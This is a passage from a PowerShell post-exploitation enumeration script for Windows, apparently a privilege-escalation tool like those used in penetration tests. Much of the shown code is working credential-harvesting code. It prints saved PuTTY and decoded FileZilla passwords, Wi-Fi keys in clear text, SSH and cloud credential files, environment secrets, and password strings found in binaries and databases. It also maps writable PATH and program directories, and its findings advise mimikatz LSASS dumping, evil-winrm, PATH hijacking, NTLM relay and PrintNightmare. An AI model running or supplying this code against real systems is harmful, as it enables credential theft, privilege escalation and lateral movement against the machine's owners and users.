        Add-Finding 'MEDIUM' 'Stored credentials in Credential Manager' 'Use cmdkey /list and runas /savecred, or extract with mimikatz.'
        $hits++
    } else {
        Write-Line '   none' 'DarkGray'
    }

    # PuTTY
    Write-Sub 'PuTTY sessions'
    $puttyRoot = 'HKCU:\Software\SimonTatham\PuTTY\Sessions'
    if (Test-Path -LiteralPath $puttyRoot) {
        foreach ($s in @(Get-ChildItem -LiteralPath $puttyRoot -ErrorAction SilentlyContinue)) {
            $p = Get-ItemProperty -LiteralPath $s.PSPath -ErrorAction SilentlyContinue
            if (-not $p) { continue }
            $line = "   {0}  host={1}  user={2}" -f $s.PSChildName, $p.HostName, $p.UserName
            Write-Line $line 'Yellow'
            if ($p.ProxyPassword) {
                Write-Line ("      proxy password: " + $p.ProxyPassword) 'Red'
                Add-Finding 'HIGH' 'Cleartext password in PuTTY session' "$($s.PSChildName): $($p.ProxyPassword)"
                $hits++
            }
        }
    } else {
        Write-Line '   none' 'DarkGray'
    }

    # FileZilla
    Write-Sub 'FileZilla'
    $fzFiles = @(
        (Join-Path $env:APPDATA 'FileZilla\sitemanager.xml'),
        (Join-Path $env:APPDATA 'FileZilla\recentservers.xml')
    )
    $fzFound = $false
    foreach ($fz in $fzFiles) {
        if (-not (Test-Path -LiteralPath $fz)) { continue }
        $fzFound = $true
        Write-Line ("   " + $fz) 'Yellow'
        try {
            [xml]$doc = Get-Content -LiteralPath $fz -Raw -ErrorAction Stop
            foreach ($srv in @($doc.SelectNodes('//Server'))) {
                $hostVal = [string]$srv.Host
                $userVal = [string]$srv.User
                $passVal = ''
                if ($srv.Pass) {
                    if ($srv.Pass -is [System.Xml.XmlElement]) {
                        $passVal = [string]$srv.Pass.InnerText
                        if (-not $passVal) { $passVal = [string]$srv.Pass.'#text' }
                    } else {
                        $passVal = [string]$srv.Pass
                    }
                }
                $decoded = ''
                if ($passVal) {
                    try { $decoded = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($passVal)) } catch { $decoded = '' }
                }
                $show = if ($decoded) { $decoded } else { $passVal }
                Write-Line ("      host={0}  user={1}  pass={2}" -f $hostVal, $userVal, $show) 'DarkYellow'
                if ($show) {
                    Add-Finding 'HIGH' 'FileZilla stored FTP credentials' "$hostVal / $userVal / $show"
                    $hits++
                }
            }
        } catch { }
    }
    if (-not $fzFound) { Write-Line '   none' 'DarkGray' }

    # WinSCP
    $winscp = Join-Path $env:APPDATA 'WinSCP.ini'
    if (Test-Path -LiteralPath $winscp) {
        Write-Sub 'WinSCP'
        Write-Line ("   " + $winscp) 'Yellow'
        $wc = Get-Content -LiteralPath $winscp -ErrorAction SilentlyContinue | Where-Object { $_ -match '(?i)(hostname|username|password)=' }
        foreach ($l in ($wc | Select-Object -First 30)) { Write-Line ("      " + $l.Trim()) 'DarkYellow' }
        Add-Finding 'INFO' 'WinSCP.ini present' 'Contains saved sessions; passwords are encrypted with the Windows profile key.'
    }

    # SSH keys / cloud creds / git
    Write-Sub 'SSH keys and developer credentials'
    foreach ($prof in (Get-ProfileDirs)) {
        $checks = @(
            @{ Path = (Join-Path $prof '.ssh'); Kind = 'dir' },
            @{ Path = (Join-Path $prof '.git-credentials'); Kind = 'file' },
            @{ Path = (Join-Path $prof '.aws\credentials'); Kind = 'file' },
            @{ Path = (Join-Path $prof '.azure\accessTokens.json'); Kind = 'file' },
            @{ Path = (Join-Path $prof '.config\gcloud\credentials.db'); Kind = 'file' },
            @{ Path = (Join-Path $prof '.netrc'); Kind = 'file' },
            @{ Path = (Join-Path $prof '.npmrc'); Kind = 'file' }
        )
        foreach ($c in $checks) {
            if (-not (Test-Path -LiteralPath $c.Path)) { continue }
            if ($c.Kind -eq 'dir') {
                $k = @(Get-ChildItem -LiteralPath $c.Path -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -notlike 'known_hosts*' })
                foreach ($f in $k) {
                    Write-Line ("   " + $f.FullName) 'Yellow'
                    Add-Finding 'HIGH' "SSH material: $($f.Name)" $f.FullName
                    $hits++
                }
            } else {
                Write-Line ("   " + $c.Path) 'Yellow'
                Add-Finding 'HIGH' "Developer credential file: $(Split-Path -Leaf $c.Path)" $c.Path
                $hits++
            }
        }
    }

    # RDP saved servers
    $rdpRoot = 'HKCU:\Software\Microsoft\Terminal Server Client\Servers'
    if (Test-Path -LiteralPath $rdpRoot) {
        Write-Sub 'Saved RDP connections'
        foreach ($s in @(Get-ChildItem -LiteralPath $rdpRoot -ErrorAction SilentlyContinue)) {
            $p = Get-ItemProperty -LiteralPath $s.PSPath -ErrorAction SilentlyContinue
            Write-Line ("   {0}  user={1}" -f $s.PSChildName, $p.UsernameHint) 'Yellow'
        }
    }

    # WDigest / cached logons
    Write-Sub 'Credential caching'
    $wd = Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' -ErrorAction SilentlyContinue
    $useLogon = $null
    if ($wd) { $useLogon = $wd.UseLogonCredential }
    Write-KV 'WDigest UseLogonCredential' ([string]$useLogon)
    if ($useLogon -eq 1) {
        Add-Finding 'HIGH' 'WDigest stores cleartext logon credentials' 'Dump LSASS (mimikatz sekurlsa::wdigest) for cleartext passwords.'
    }
    $winlogon = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -ErrorAction SilentlyContinue
    if ($winlogon -and $winlogon.CachedLogonsCount) {
        Write-KV 'CachedLogonsCount' $winlogon.CachedLogonsCount
    }

    # Environment secrets
    Write-Sub 'Environment variables that look sensitive'
    $envHits = @(Get-ChildItem Env: | Where-Object { $_.Name -match '(?i)(pass|pwd|secret|token|api[_-]?key|access[_-]?key|cred)' })
    if ($envHits.Count -gt 0) {
        foreach ($e in $envHits) {
            Write-Line ("   {0}={1}" -f $e.Name, $e.Value) 'Yellow'
        }
        Add-Finding 'MEDIUM' 'Sensitive-looking environment variables' (($envHits | ForEach-Object { $_.Name }) -join ', ')
        $hits++
    } else {
        Write-Line '   none' 'DarkGray'
    }

    # Wi-Fi
    if ($script:FullMode) {
        Write-Sub 'Saved Wi-Fi profiles'
        $wlan = @()
        try { $wlan = @(& netsh wlan show profiles 2>$null) } catch { }
        $names = @()
        foreach ($l in $wlan) {
            if ($l -match '(?i)All User Profile\s*:\s*(.+)$') { $names += $matches[1].Trim() }
        }
        if ($names.Count -eq 0) {
            Write-Line '   none' 'DarkGray'
        } else {
            foreach ($n in $names) {
                $detail = @()
                try { $detail = @(& netsh wlan show profile name="$n" key=clear 2>$null) } catch { }
                $key = ''
                foreach ($d in $detail) {
                    if ($d -match '(?i)Key Content\s*:\s*(.+)$') { $key = $matches[1].Trim() }
                }
                if ($key) {
                    Write-Line ("   {0}  ->  {1}" -f $n, $key) 'Red'
                    Add-Finding 'HIGH' "Wi-Fi key: $n" $key
                    $hits++
                } else {
                    Write-Line ("   {0}" -f $n) 'DarkGray'
                }
            }
        }
    }

    if ($script:FullMode) {
        if (-not $NoBinaries) {
            $binHits = Invoke-BinarySecretScan
            if ($binHits -gt 0) { $hits += $binHits }
        }
        if (-not $NoDBs) {
            $dbHits = Invoke-DatabaseStringScan
            if ($dbHits -gt 0) { $hits += $dbHits }
        }
    }

    if ($hits -eq 0) {
        Write-Line ''
        Write-Line '  No credentials surfaced from the standard locations.' 'DarkGray'
    }
}

function Invoke-BinarySecretScan {
    Write-Sub 'Password-like strings in binaries'

    $exeRoots = @('C:\Users', 'C:\Tools', 'C:\ProgramData', 'C:\inetpub', 'C:\Temp', 'C:\Windows\Temp')
    $dllRoots = @('C:\Tools', 'C:\ProgramData', 'C:\inetpub')
    $bins     = [System.Collections.Generic.List[object]]::new()
    $seen     = [System.Collections.Generic.HashSet[string]]::new([StringComparer]::OrdinalIgnoreCase)
    $maxSize  = 15MB
    $maxFiles = [Math]::Max(1, $MaxBinaries)

    foreach ($root in $exeRoots) {
        if (-not (Test-Path -LiteralPath $root)) { continue }
        foreach ($f in @(Get-ChildItem -LiteralPath $root -Recurse -File -Filter '*.exe' -ErrorAction SilentlyContinue)) {
            if ($f.Length -lt 1024 -or $f.Length -gt $maxSize) { continue }
            if ($seen.Add($f.FullName)) { $bins.Add($f) }
        }
    }
    foreach ($root in $dllRoots) {
        if (-not (Test-Path -LiteralPath $root)) { continue }
        foreach ($f in @(Get-ChildItem -LiteralPath $root -Recurse -File -Filter '*.dll' -ErrorAction SilentlyContinue)) {
            if ($f.Length -lt 1024 -or $f.Length -gt $maxSize) { continue }
            if ($seen.Add($f.FullName)) { $bins.Add($f) }
        }
    }

    if ($bins.Count -eq 0) {
        Write-Line '   no binaries to scan' 'DarkGray'
        return 0
    }

    # Prefer user-dropped EXEs (C:\Users\<user>\tool.exe) and drop folders, then tools/web roots.
    $prio = @{}
    foreach ($b in $bins) {
        $p = 3
        if ($b.FullName -match '^[A-Za-z]:\\Users\\[^\\]+\\[^\\]+\.exe$') { $p = 0 }
        elseif ($b.FullName -match '(?i)\\(Desktop|Downloads|Documents|Temp)\\[^\\]+\.(exe|dll)$') { $p = 1 }
        elseif ($b.FullName -match '(?i)\\(inetpub|Tools|ProgramData)\\') { $p = 2 }
        $prio[$b.FullName] = $p
    }
    $bins = @($bins | Sort-Object @{ Expression = { $prio[$_.FullName] } }, @{ Expression = { $_.LastWriteTime }; Descending = $true } | Select-Object -First $maxFiles)

    Write-Line ("   scanning {0} binaries for embedded strings..." -f $bins.Count) 'DarkGray'
    $found = 0
    $swScan = [System.Diagnostics.Stopwatch]::StartNew()
    foreach ($b in $bins) {
        if ($BinaryTimeout -gt 0 -and $swScan.Elapsed.TotalSeconds -ge $BinaryTimeout) {
            Write-Line ("   ... time limit ({0}s) reached, stopping binary scan" -f $BinaryTimeout) 'DarkGray'
            break
        }
        $strs = @(Get-FileStrings -Path $b.FullName -MinLen 5)
        if ($strs.Count -eq 0) { continue }
        $shown = 0
        for ($i = 0; $i -lt $strs.Count; $i++) {
            $s = $strs[$i]
            if (-not $s -or $s.Length -gt 120) { continue }
            $hit = $false
            if (Test-PasswordLikeToken -s $s -Strict) { $hit = $true }
            if ($s -match '(?i)(password|passwd|pwd)\s*[:=]\s*\S{4,}') { $hit = $true }
            if ($hit) {
                if ($shown -lt 12) {
                    Write-Line ("     {0}  {1}" -f $b.FullName, $s) 'DarkYellow'
                    $shown++
                }
                Add-Finding 'HIGH' 'Possible password string in binary' "$($b.FullName) :: $s"
                $found++
            } elseif ($s -match '(?i)(password|passwd|pwd)') {
                for ($j = $i + 1; $j -lt [Math]::Min($i + 4, $strs.Count); $j++) {
                    $n = $strs[$j]
                    if (-not $n -or $n.Length -lt 4 -or $n.Length -gt 80) { continue }
                    if (Test-PasswordLikeToken -s $n -Strict) {
                        if ($shown -lt 12) {
                            Write-Line ("     {0}  {1}  (near '{2}')" -f $b.FullName, $n, $s) 'DarkYellow'
                            $shown++
                        }
                        Add-Finding 'HIGH' 'Possible password string in binary' "$($b.FullName) :: $n (near '$s')"
                        $found++
                        break
                    }
                }
            }
            if ($found -ge 40) { break }
        }
        if ($found -ge 40) { break }
    }

    if ($found -eq 0) {
        Write-Line '   no embedded password strings found' 'DarkGray'
    } else {
        Add-Finding 'HIGH' 'Embedded password-like strings in binaries' "$found candidate string(s) in $($bins.Count) binaries"
    }
    return $found
}

function Invoke-DatabaseStringScan {
    Write-Sub 'Database / dump strings'

    $roots = @('C:\Users', 'C:\ProgramData', 'C:\inetpub', 'C:\Temp', 'C:\Windows\Temp')
    $patterns = @('*.db', '*.sqlite', '*.sqlite3', '*.mdb', '*.accdb', '*.bak', '*.dump', 'db')
    $files = [System.Collections.Generic.List[object]]::new()
    $seen = [System.Collections.Generic.HashSet[string]]::new([StringComparer]::OrdinalIgnoreCase)
    $maxSize = 20MB

    foreach ($root in $roots) {
        if (-not (Test-Path -LiteralPath $root)) { continue }
        foreach ($pattern in $patterns) {
            foreach ($f in @(Get-ChildItem -LiteralPath $root -Recurse -File -Filter $pattern -ErrorAction SilentlyContinue)) {
                if ($f.Length -lt 512 -or $f.Length -gt $maxSize) { continue }
                if ($seen.Add($f.FullName)) { $files.Add($f) }
            }
        }
    }

    if ($files.Count -eq 0) {
        Write-Line '   no database/dump files found' 'DarkGray'
        return 0
    }
    $files = @($files | Sort-Object LastWriteTime -Descending | Select-Object -First 40)
    Write-Line ("   scanning {0} database/dump files..." -f $files.Count) 'DarkGray'

    $found = 0
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    foreach ($f in $files) {
        if ($BinaryTimeout -gt 0 -and $sw.Elapsed.TotalSeconds -ge $BinaryTimeout) {
            Write-Line ("   ... time limit ({0}s) reached, stopping database scan" -f $BinaryTimeout) 'DarkGray'
            break
        }
        $strs = @(Get-FileStrings -Path $f.FullName -MinLen 4)
        if ($strs.Count -eq 0) { continue }
        $interesting = @($strs | Where-Object {
            $_ -and $_.Length -ge 4 -and $_.Length -le 120 -and (
                $_ -match '(?i)(password|passwd|pwd|secret|token|api[_-]?key|connectionstring|user(name)?|login|admin)' -or
                (Test-PasswordLikeToken -s $_ -Strict)
            )
        } | Select-Object -Unique -First 25)
        if ($interesting.Count -eq 0) { continue }
        Write-Line ("   " + $f.FullName) 'Yellow'
        foreach ($s in ($interesting | Select-Object -First 15)) {
            Write-Line ("      " + $s) 'DarkYellow'
        }
        Add-Finding 'MEDIUM' "Credential-like strings in database/dump: $($f.Name)" $f.FullName
        $found++
        if ($found -ge 20) { break }
    }

    if ($found -eq 0) {
        Write-Line '   no credential-like strings in databases/dumps' 'DarkGray'
    }
    return $found
}

# ---------------------------------------------------------------------------
# Section: Network
# ---------------------------------------------------------------------------
function Invoke-Network {
    Write-Section 'Network'

    Write-Sub 'Interfaces'
    $cfg = @()
    try { $cfg = @(Get-NetIPConfiguration -ErrorAction Stop) } catch { }
    if ($cfg.Count -gt 0) {
        foreach ($c in $cfg) {
            $ips = @()
            foreach ($a in @($c.IPv4Address)) { if ($a) { $ips += ("{0}/{1}" -f $a.IPAddress, $a.PrefixLength) } }
            if ($ips.Count -eq 0) { continue }
            $gw = ''
            foreach ($g in @($c.IPv4DefaultGateway)) { if ($g) { $gw = $g.NextHop; break } }
            $dns = @()
            foreach ($d in @($c.DNSServer)) { if ($d) { $dns += $d.ServerAddresses } }
            Write-Line ("   {0,-28} {1,-22} GW:{2}  DNS:{3}" -f $c.InterfaceAlias, ($ips -join ','), $gw, (($dns | Select-Object -Unique) -join ','))
        }
    } else {
        $ipc = @()
        try { $ipc = @(& ipconfig /all 2>$null) } catch { }
        foreach ($l in $ipc) { if ($l -match '\S') { Write-Line ("   " + $l.TrimEnd()) } }
    }

    Write-Sub 'Listening ports'
    $rows = [System.Collections.Generic.List[object]]::new()
    $tcp = $null
    try { $tcp = @(Get-NetTCPConnection -State Listen -ErrorAction Stop) } catch { }
    if ($tcp -and $tcp.Count -gt 0) {
        foreach ($t in $tcp) {
            $rows.Add([pscustomobject]@{ Proto = 'tcp'; Local = ("{0}:{1}" -f $t.LocalAddress, $t.LocalPort); Port = [int]$t.LocalPort; Pid = [int]$t.OwningProcess })
        }
    }
    $udp = $null
    try { $udp = @(Get-NetUDPEndpoint -ErrorAction Stop) } catch { }
    if ($udp -and $udp.Count -gt 0) {
        foreach ($u in $udp) {
            $rows.Add([pscustomobject]@{ Proto = 'udp'; Local = ("{0}:{1}" -f $u.LocalAddress, $u.LocalPort); Port = [int]$u.LocalPort; Pid = [int]$u.OwningProcess })
        }
    }
    if ($rows.Count -eq 0) {
        $ns = @()
        try { $ns = @(& netstat -ano 2>$null) } catch { }
        foreach ($l in $ns) {
            if ($l -match '^\s*TCP\s+(\S+):(\d+)\s+\S+\s+LISTENING\s+(\d+)') {
                $rows.Add([pscustomobject]@{ Proto = 'tcp'; Local = ($matches[1] + ':' + $matches[2]); Port = [int]$matches[2]; Pid = [int]$matches[3] })
            } elseif ($l -match '^\s*UDP\s+(\S+):(\d+)\s+\S+\s+(\d+)') {
                $rows.Add([pscustomobject]@{ Proto = 'udp'; Local = ($matches[1] + ':' + $matches[2]); Port = [int]$matches[2]; Pid = [int]$matches[3] })
            }
        }
    }

    $procMap = @{}
    foreach ($p in @(Get-Process -ErrorAction SilentlyContinue)) { $procMap[[int]$p.Id] = $p.ProcessName }
    $interesting = @(21, 22, 23, 25, 53, 80, 88, 110, 135, 139, 143, 389, 443, 445, 636, 1433, 1521, 2049, 2375, 3000, 3268, 3306, 3389, 5432, 5601, 5900, 5985, 5986, 6379, 8000, 8080, 8443, 9000, 9200, 27017)
    foreach ($r in ($rows | Sort-Object Port, Proto -Unique)) {
        $pname = ''
        if ($procMap.ContainsKey($r.Pid)) { $pname = $procMap[$r.Pid] }
        $star = ' '
        $color = 'Gray'
        if ($interesting -contains $r.Port) { $star = '*'; $color = 'Yellow' }
        if (@(3389, 5985, 5986, 445, 1433, 3306) -contains $r.Port) { $star = '!'; $color = 'Red' }
        Write-Line ("  {0} {1,-6} {2,-24} pid={3,-6} {4}" -f $star, $r.Proto, $r.Local, $r.Pid, $pname) $color
    }
    if ($rows.Count -eq 0) { Write-Line '   none' 'DarkGray' }

    Write-Sub 'Established connections'
    $est = $null
    try { $est = @(Get-NetTCPConnection -State Established -ErrorAction Stop) } catch { }
    $estShown = 0
    foreach ($e in $est) {
        $ra = [string]$e.RemoteAddress
        if ($ra -match '^(127\.|::1|0\.0\.0\.0)') { continue }
        $pname = ''
        if ($procMap.ContainsKey([int]$e.OwningProcess)) { $pname = $procMap[[int]$e.OwningProcess] }
        Write-Line ("   {0}:{1} -> {2}:{3}  pid={4} {5}" -f $e.LocalAddress, $e.LocalPort, $ra, $e.RemotePort, $e.OwningProcess, $pname)
        $estShown++
        if ($estShown -ge 25) { break }
    }
    if ($estShown -eq 0) { Write-Line '   none' 'DarkGray' }

    Write-Sub 'Remote access and SMB posture'
    $rdpTs = Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' -ErrorAction SilentlyContinue
    if ($rdpTs) {
        $denyRdp = $rdpTs.fDenyTSConnections
        if ($denyRdp -eq 0) {
            Write-KV 'RDP' 'enabled (fDenyTSConnections=0)' 'Green'
            Add-Finding 'INFO' 'RDP is enabled' 'Useful for lateral movement with valid creds; check NLA.'
        } else {
            Write-KV 'RDP' ("disabled (fDenyTSConnections=$denyRdp)") 'DarkGray'
        }
    } else {
        Write-KV 'RDP' 'unknown' 'DarkGray'
    }

    $winrmSvc = Get-Service WinRM -ErrorAction SilentlyContinue
    if ($winrmSvc) {
        Write-KV 'WinRM service' $winrmSvc.Status
        if ($winrmSvc.Status -eq 'Running') {
            Add-Finding 'INFO' 'WinRM is running' 'Use evil-winrm / netexec with valid credentials.'
        }
    } else {
        Write-KV 'WinRM service' 'not installed' 'DarkGray'
    }

    $spoolSvc = Get-Service Spooler -ErrorAction SilentlyContinue
    if ($spoolSvc) {
        Write-KV 'Print Spooler' $spoolSvc.Status $(if ($spoolSvc.Status -eq 'Running') { 'Yellow' } else { 'DarkGray' })
        if ($spoolSvc.Status -eq 'Running') {
            Add-Finding 'MEDIUM' 'Print Spooler is running' 'PrintNightmare / printerbug coercion may be possible.'
        }
    }

    $smbCfg = $null
    try { $smbCfg = Get-SmbServerConfiguration -ErrorAction Stop } catch { }
    if ($smbCfg) {
        Write-KV 'SMBv1' ([string]$smbCfg.EnableSMB1Protocol) $(if ($smbCfg.EnableSMB1Protocol) { 'Yellow' } else { 'DarkGray' })
        Write-KV 'SMB signing required' ([string]$smbCfg.RequireSecuritySignature) $(if ($smbCfg.RequireSecuritySignature) { 'Green' } else { 'Yellow' })
        if (-not $smbCfg.RequireSecuritySignature) {
            Add-Finding 'MEDIUM' 'SMB signing is not required' 'NTLM relay to SMB may be possible.'
        }
        if ($smbCfg.EnableSMB1Protocol) {
            Add-Finding 'MEDIUM' 'SMBv1 is enabled' 'Legacy protocol; look for relay/exploit paths.'
        }
    }

    Write-Sub 'Shares and mapped drives'
    $shares = $null
    try { $shares = @(Get-SmbShare -ErrorAction Stop) } catch { }
    if ($shares -and $shares.Count -gt 0) {
        $defaultShares = @('C$', 'ADMIN$', 'IPC$', 'PRINT$')
        foreach ($sh in $shares) {
            Write-Line ("   {0,-20} {1}" -f $sh.Name, $sh.Path)
            if ($defaultShares -notcontains $sh.Name -and $sh.Path -and (Test-Path -LiteralPath $sh.Path)) {
                if (Test-FileWritableCached $sh.Path) {
                    Write-Line ("      WRITABLE: " + $sh.Path) 'Red'
                    Add-Finding 'HIGH' "Writable SMB share: $($sh.Name)" $sh.Path
                }
            }
        }
    } else {
        $ns2 = @()
        try { $ns2 = @(& net share 2>$null) } catch { }
        foreach ($l in $ns2) {
            if ($l -match '^(\S+)\s+(\S.*)$' -and $l -notmatch '^(Share name|----)') {
                Write-Line ("   " + $l.TrimEnd())
            }
        }
    }
    $nu = @()
    try { $nu = @(& net use 2>$null) } catch { }
    foreach ($l in $nu) {
        if ($l -match '^\s*(?:OK|Disconnected|Unavailable)?\s*(\S:)\s+(\S+)') {
            Write-Line ("   mapped {0} -> {1}" -f $matches[1], $matches[2])
        }
    }

    $smbSessions = @()
    try { $smbSessions = @(Get-SmbSession -ErrorAction Stop) } catch { }
    if ($smbSessions.Count -gt 0) {
        Write-Sub 'SMB sessions'
        foreach ($s in $smbSessions) {
            Write-Line ("   {0,-24} user={1} opens={2}" -f $s.ClientComputerName, $s.ClientUserName, $s.NumOpens) 'Yellow'
        }
        Add-Finding 'INFO' 'Active SMB sessions' 'Potential users/sessions to target or hijack.'
    }

    Write-Sub 'Hosts file entries'
    $hostsFile = Join-Path $env:SystemRoot 'System32\drivers\etc\hosts'
    if (Test-Path -LiteralPath $hostsFile) {
        $hl = @(Get-Content -LiteralPath $hostsFile -ErrorAction SilentlyContinue | Where-Object { $_ -and $_ -notmatch '^\s*#' })
        if ($hl.Count -gt 0) { foreach ($l in $hl) { Write-Line ("   " + $l.Trim()) } }
        else { Write-Line '   none' 'DarkGray' }
    }

    Write-Sub 'Proxy configuration'
    $px = @()
    try { $px = @(& netsh winhttp show proxy 2>$null) } catch { }
    foreach ($l in $px) { if ($l -match '\S') { Write-Line ("   " + $l.TrimEnd()) } }

    if ($script:FullMode) {
        Write-Sub 'DNS cache'
        $dns = $null
        try { $dns = @(Get-DnsClientCache -ErrorAction Stop) } catch { }
        $seen = @{}
        $n = 0
        foreach ($d in $dns) {
            if (-not $d.Entry -or $seen.ContainsKey($d.Entry)) { continue }
            $seen[$d.Entry] = $true
            Write-Line ("   " + $d.Entry)
            $n++
            if ($n -ge 30) { break }
        }
        if ($n -eq 0) { Write-Line '   empty' 'DarkGray' }
    }
}

# ---------------------------------------------------------------------------
# Section: Writable locations
# ---------------------------------------------------------------------------
function Invoke-Writable {
    Write-Section 'Writable locations'

    Write-Sub 'PATH directories'
    $pathDirs = @($env:PATH -split ';' | Where-Object { $_ -and $_.Trim() })
    $any = $false
    foreach ($d in $pathDirs) {
        $d = $d.Trim().Trim('"')
        if (-not $d) { continue }
        if (-not (Test-Path -LiteralPath $d)) { continue }
        if (Test-FileWritableCached $d) {
            $any = $true
            Write-Line ("   WRITABLE  " + $d) 'Red'
            Add-Finding 'HIGH' "Writable directory in PATH: $d" 'Drop a fake executable that an admin/service will resolve from PATH.'
        }
    }
    if (-not $any) { Write-Line '   no writable PATH directories' 'DarkGray' }

    Write-Sub 'Common drop locations'
    $common = @(
        'C:\',
        'C:\Temp',
        'C:\Windows\Temp',
        $env:PUBLIC,
        $env:ProgramData,
        $env:USERPROFILE,
        $env:APPDATA,
        $env:LOCALAPPDATA,
        $env:TEMP,
        'C:\inetpub',
        'C:\inetpub\wwwroot',
        'C:\xampp',
        'C:\xampp\apache\bin',
        'C:\xampp\mysql\bin',
        'C:\wamp',
        'C:\wamp64',
        'C:\Windows\System32\spool\drivers'
    )
    foreach ($d in ($common | Select-Object -Unique)) {
        if (-not $d) { continue }
        if (-not (Test-Path -LiteralPath $d)) { continue }
        if (Test-FileWritableCached $d) {
            Write-Line ("   WRITABLE  " + $d) 'Yellow'
            if ($d -eq 'C:\') {
                Add-Finding 'HIGH' 'C:\ root is writable' 'Unquoted service paths become trivially exploitable (e.g. C:\Program.exe).'
            }
        }
    }

    Write-Sub 'Writable subdirectories of Program Files / C:\'
    $bases = @('C:\Program Files', 'C:\Program Files (x86)', 'C:\')
    $shown = 0
    foreach ($b in $bases) {
        if (-not (Test-Path -LiteralPath $b)) { continue }
        foreach ($d in @(Get-ChildItem -LiteralPath $b -Directory -Force -ErrorAction SilentlyContinue)) {
            if ($shown -ge 40) { break }
            if (Test-FileWritableCached $d.FullName) {
                Write-Line ("   WRITABLE  " + $d.FullName) 'Yellow'
                if ($b -like 'C:\Program Files*') {
                    Add-Finding 'MEDIUM' "Writable application directory: $($d.FullName)" 'Can replace binaries/DLLs loaded by that app (often runs as admin).'
                }
                $shown++
            }
        }
    }
    if ($shown -eq 0) { Write-Line '   none of interest' 'DarkGray' }
}

# ---------------------------------------------------------------------------
# Section: Files of interest
# ---------------------------------------------------------------------------
function Get-FileCategory {
    param([string]$Name)
    $n = $Name.ToLowerInvariant()
    if ($script:FileNameHits.ContainsKey($n)) { return $script:FileNameHits[$n] }
    $ext = [System.IO.Path]::GetExtension($n)
    if (-not $ext) { return $null }
    foreach ($k in $script:FileCats.Keys) {
        if ($script:FileCats[$k] -contains $ext) { return $k }
    }
    return $null
}

$script:FileCats = [ordered]@{
    'Secrets'   = @('.kdbx', '.kdb', '.key', '.pem', '.pfx', '.p12', '.ppk', '.ovpn', '.rdg', '.rdp', '.env', '.mobileconfig', '.jks', '.keystore')
    'Databases' = @('.sqlite', '.sqlite3', '.db', '.mdb', '.accdb', '.sql', '.bak', '.dump')
    'Archives'  = @('.zip', '.7z', '.rar', '.tar', '.gz', '.tgz', '.bz2', '.xz', '.cab', '.iso', '.vhd', '.vhdx', '.wim')
    'Configs'   = @('.ini', '.conf', '.cfg', '.properties', '.yml', '.yaml', '.xml', '.json', '.config', '.toml', '.cnf')
    'Scripts'   = @('.ps1', '.bat', '.cmd', '.vbs', '.sh', '.py', '.rb', '.pl')
    'Docs'      = @('.doc', '.docx', '.xls', '.xlsx', '.pdf', '.rtf', '.csv', '.txt', '.md')
}

$script:FileNameHits = @{
    'id_rsa'                 = 'Secrets'
    'id_dsa'                 = 'Secrets'
    'id_ecdsa'               = 'Secrets'
    'id_ed25519'             = 'Secrets'
    'unattend.xml'           = 'Secrets'
    'autounattend.xml'       = 'Secrets'
    'sysprep.inf'            = 'Secrets'
    'sysprep.xml'            = 'Secrets'
    '.git-credentials'       = 'Secrets'
    '.netrc'                 = 'Secrets'
    '.npmrc'                 = 'Secrets'
    'web.config'             = 'Configs'
    'groups.xml'             = 'Configs'
    'services.xml'           = 'Configs'
    'scheduledtasks.xml'     = 'Configs'
    'drives.xml'             = 'Configs'
    'consolehost_history.txt' = 'Secrets'
    'sitemanager.xml'        = 'Secrets'
    'recentservers.xml'      = 'Secrets'
    'winscp.ini'             = 'Secrets'
}

function Find-InterestingFiles {
    param([object[]]$Roots, [int]$BaseDepth)

    $caps = @{ Secrets = 100; Databases = 70; Archives = 70; Configs = 220; Scripts = 100; Docs = 100 }
    $counts = @{}
    foreach ($k in @($caps.Keys)) { $counts[$k] = 0 }
    $results = [System.Collections.Generic.List[object]]::new()
    $seen = [System.Collections.Generic.HashSet[string]]::new([StringComparer]::OrdinalIgnoreCase)

    foreach ($spec in $Roots) {
        $root = $spec.Path
        $maxDepth = $BaseDepth
        if ($spec.ContainsKey('Depth') -and $null -ne $spec.Depth) { $maxDepth = [int]$spec.Depth }
        if (-not $root -or -not (Test-Path -LiteralPath $root)) { continue }

        $stack = [System.Collections.Generic.Stack[object]]::new()
        $stack.Push(@($root, 0))
        while ($stack.Count -gt 0) {
            $cur = $stack.Pop()
            $dir = [string]$cur[0]
            $lvl = [int]$cur[1]

            $files = @()
            try { $files = @(Get-ChildItem -LiteralPath $dir -File -Force -ErrorAction SilentlyContinue) } catch { }
            foreach ($f in $files) {
                if (-not $seen.Add($f.FullName)) { continue }
                $cat = Get-FileCategory $f.Name
                if (-not $cat) { continue }
                if ($counts[$cat] -ge $caps[$cat]) { continue }
                $counts[$cat]++
                $results.Add([pscustomobject]@{
                    Category = $cat
                    FullName = $f.FullName
                    Name     = $f.Name
                    Size     = $f.Length
                    Modified = $f.LastWriteTime
                })
            }

            $allFull = $true
            foreach ($k in @($caps.Keys)) {
                if ($counts[$k] -lt $caps[$k]) { $allFull = $false; break }
            }
            if ($allFull) { break }

            if ($lvl -ge $maxDepth) { continue }
            $dirs = @()
            try { $dirs = @(Get-ChildItem -LiteralPath $dir -Directory -Force -ErrorAction SilentlyContinue) } catch { }
            foreach ($d in $dirs) {
                if (([int]$d.Attributes -band [int][System.IO.FileAttributes]::ReparsePoint) -ne 0) { continue }
                $nm = $d.Name.ToLowerInvariant()
                if ($script:SkipDirs -contains $nm) { continue }
                $stack.Push(@($d.FullName, ($lvl + 1)))
            }
        }
    }
    return $results
}

function Invoke-FileHunt {
    Write-Section 'Files of interest'
    Write-Line '  Searching common user / web / staging locations...' 'DarkGray'

    $roots = @()
    $roots += @{ Path = 'C:\Users'; Depth = $Depth + 1 }
    if ($env:USERPROFILE -and -not ($env:USERPROFILE -like 'C:\Users\*')) {
        $roots += @{ Path = $env:USERPROFILE; Depth = $Depth + 1 }
    }
    $roots += @{ Path = 'C:\ProgramData'; Depth = 4 }
    $roots += @{ Path = 'C:\Temp'; Depth = 4 }
    $roots += @{ Path = 'C:\Windows\Temp'; Depth = 4 }
    foreach ($w in @('C:\inetpub', 'C:\xampp', 'C:\wamp', 'C:\wamp64')) {
        $roots += @{ Path = $w; Depth = 6 }
    }
    if ($script:FullMode) {
